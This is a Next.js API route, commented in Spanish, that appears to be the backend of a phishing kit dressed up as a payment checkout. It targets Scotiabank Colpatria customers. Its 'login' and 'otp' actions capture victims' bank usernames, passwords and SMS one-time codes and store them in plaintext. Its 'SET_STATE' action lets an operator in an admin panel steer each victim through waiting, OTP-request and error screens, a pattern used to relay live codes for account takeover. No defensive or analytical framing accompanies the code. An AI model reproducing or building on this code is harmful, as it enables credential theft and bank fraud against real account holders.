import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type ColpatriaFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      user?: string;
      pass?: string;
      otp?: string;
      nextState?: ColpatriaFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Colpatria - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `COLPATRIA_OPERATOR_${nextState}`,
        `Operador cambió estado de Scotiabank Colpatria a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "Scotiabank Colpatria (3f8a1e9c)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control Scotiabank Colpatria"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Usuario + Contraseña)
    if (body.action === "login") {
      const { user, pass } = body;

      if (!user || !pass) {
        return NextResponse.json(
          { error: "Usuario y contraseña son obligatorios." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Colpatria - Usuario",
          value: user,
        },
        {
          label: "Colpatria - Contraseña",
          value: pass,
        },
        {
          label: "Colpatria - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "COLPATRIA_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales Colpatria: ${user}`,
        {
          user,
          pass,
          banco: "Scotiabank Colpatria (3f8a1e9c)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía Código OTP (SMS)
    if (body.action === "otp") {
      const { otp } = body;

      if (!otp) {
        return NextResponse.json(
          { error: "El código OTP es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Colpatria - Código OTP (SMS)",
          value: otp,
        },
        {
          label: "Colpatria - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "COLPATRIA_OTP_SUBMITTED",
        `Cliente ingresó OTP Colpatria: ${otp}`,
        {
          otp,
          banco: "Scotiabank Colpatria (3f8a1e9c)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (error) {
    console.error("Error en API Colpatria (3f8a1e9c):", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    const sessionId = searchParams.get("sessionId");

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const flowStateRow = session.result?.details?.find(
      (d) => d.label === "Colpatria - Estado Flujo"
    );

    return NextResponse.json(
      {
        sessionId: session.sessionId,
        status: session.status,
        flowState: (flowStateRow?.value as ColpatriaFlowState) || "LOGIN",
      },
      { status: 200 }
    );
  } catch (error) {
    console.error("Error al consultar estado Colpatria:", error);
    return NextResponse.json(
      { error: "Error al consultar estado." },
      { status: 500 }
    );
  }
}
